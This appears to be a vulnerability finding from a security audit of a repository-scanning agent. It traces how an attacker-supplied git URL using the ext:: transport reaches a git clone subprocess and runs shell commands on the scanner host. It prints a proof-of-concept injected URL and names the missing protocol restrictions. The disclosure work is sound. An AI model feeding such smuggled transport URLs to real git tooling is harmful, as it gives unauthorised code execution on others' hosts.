# VULN-001 — CWE-78 unrestricted git transport → RCE (High+)

**Sink:** `vulnhunter-agent/agent/clone.py:119` (`git clone ... -- <effective_url> <target>`)
**Entry:** operator/attacker-submitted `repo_url` (`__main__.py:902` → `shallow_clone`)

## Static Data Flow Trace

```
1. ENTRY: Attacker submits scan target repo_url:
     repo_url = 'ext::sh -c "id>/tmp/pwned" %M'
   -> __main__.py:902  repo_url = args.targets[0]
   -> clone.py:56      shallow_clone(repo_url, clone_base_dir, ...)

2. NAME DERIVATION (no scheme check):
   -> clone.py:81      target = base / _derive_repo_name(repo_url)
   -> _derive_repo_name uses urlparse().path only; scheme 'ext' is ignored,
      never validated against an allowlist.

3. TOKEN INJECTION (pass-through for non-http):
   -> clone.py:98      effective_url = inject_token(repo_url, ...)
   -> _url.inject_token returns non-http(s) URLs unchanged → 'ext::sh -c ...'

4. OPTION GUARD (does NOT block transports):
   -> clone.py:109     _reject_option_like(effective_url, "clone URL")
   -> clone.py:38      only rejects values starting with '-'.
      'ext::sh -c ...' does NOT start with '-' → PASSES.

5. SINK: static argv, no GIT_ALLOW_PROTOCOL / protocol.ext.allow set
   -> clone.py:118-119 subprocess.run([git,"clone","--progress","--depth","1",
                        "--","ext::sh -c \"id>/tmp/pwned\" %M", str(target)], env=env)
   -> env only sets GIT_TERMINAL_PROMPT=0 (clone.py:96); git's default
      protocol.ext.allow=user permits ext:: for a user-initiated clone.

6. IMPACT: git executes `sh -c "id>/tmp/pwned"` on the scanner host BEFORE any
   scanning begins. Full remote code execution as the scanner service account.
   Also reachable via clone_at_commit (shares shallow_clone) and
   clone_additional_repo (verify_resolve.py:148).
```

## What the attacker gains
Arbitrary command execution on the scanner host at clone time. The `--` separator
and dash-rejection defend only against argv option injection (CWE-88), not against
malicious git transports (`ext::`, `file://`, `fd::`). No `GIT_ALLOW_PROTOCOL`
env var nor `-c protocol.ext.allow=never` is set.


---

**Exploit test:** [`exploit_tests/test_vuln_001_git_ext_transport_rce.py`](../exploit_tests/test_vuln_001_git_ext_transport_rce.py)
**Back to report:** [README.md](../README.md)
